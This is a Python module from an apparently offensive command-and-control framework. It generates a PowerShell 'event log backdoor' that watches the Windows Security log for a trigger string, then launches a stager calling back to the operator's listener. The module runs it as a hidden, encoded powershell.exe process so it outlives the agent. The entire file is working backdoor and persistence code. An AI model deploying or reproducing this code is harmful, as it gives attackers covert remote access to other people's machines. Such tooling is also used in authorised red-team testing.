from simaptic.server.common import helpers
from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.utils.module_util import write_module_outfile
from simaptic.server.utils.option_util import coerce_legacy_value


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        script = """
function Invoke-EventLogBackdoor
{
    Param(
    [Parameter(Mandatory=$False,Position=1)]
    [string]$Trigger="HACKER",
    [Parameter(Mandatory=$False,Position=2)]
    [int]$Timeout=0,
    [Parameter(Mandatory=$False,Position=3)]
    [int]$Sleep=30
    )
    $running=$True
    $match =""
    $starttime = Get-Date
    while($running)
    {
        if ($Timeout -ne 0 -and ($([DateTime]::Now) -gt $starttime.addseconds($Timeout)))
        {
            $running=$False
        }
        $d = Get-Date
        $NewEvents = Get-WinEvent -FilterHashtable @{logname='Security'; StartTime=$d.AddSeconds(-$Sleep)} -ErrorAction SilentlyContinue | fl Message | Out-String

        if($NewEvents -match $Trigger)
        {
            REPLACE_LAUNCHER
            $running=$False
        }
        else
        {
            Start-Sleep -s $Sleep
        }
    }
}
Invoke-EventLogBackdoor"""

        listener_name = params["Listener"]

        if not context.main_menu.listenersv2.get_active_listener_by_name(listener_name):
            # not a valid listener, return nothing for the script
            raise ModuleValidationException("Invalid listener: " + listener_name)

        stager_code = context.main_menu.stagergenv2.generate_launcher(
            listener_name=listener_name,
            language="powershell",
            obfuscate=False,
            encode=False,
        )

        if not stager_code:
            raise ModuleValidationException("Error in launcher generation.")
        script = script.replace("REPLACE_LAUNCHER", stager_code)

        for option, raw_value in params.items():
            values = coerce_legacy_value(raw_value)
            if (
                (
                    option.lower() != "agent"
                    and option.lower() != "listener"
                    and option.lower() != "outfile"
                )
                and values
                and values != ""
            ):
                if values.lower() == "true":
                    # if we're just adding a switch
                    script += " -" + str(option)
                else:
                    script += " -" + str(option) + " " + str(values)

        out_file = params["OutFile"]
        if out_file != "":
            out_path = write_module_outfile(out_file, script)
            raise ModuleValidationException(
                f"[+] PowerBreach eventlog backdoor written to {out_path}"
            )

        # transform the backdoor into something launched by powershell.exe
        # so it survives the agent exiting
        modifiable_launcher = "powershell.exe -noP -sta -w 1 -enc "
        launcher = helpers.powershell_launcher(script, modifiable_launcher)
        stager_code = "C:\\Windows\\System32\\WindowsPowershell\\v1.0\\" + launcher
        parts = stager_code.split(" ")

        # set up the start-process command so no new windows appears
        script = "Start-Process -NoNewWindow -FilePath '{}' -ArgumentList '{}'; 'PowerBreach Invoke-EventLogBackdoor started'".format(
            parts[0], " ".join(parts[1:])
        )

        return context.finish_inline(script)
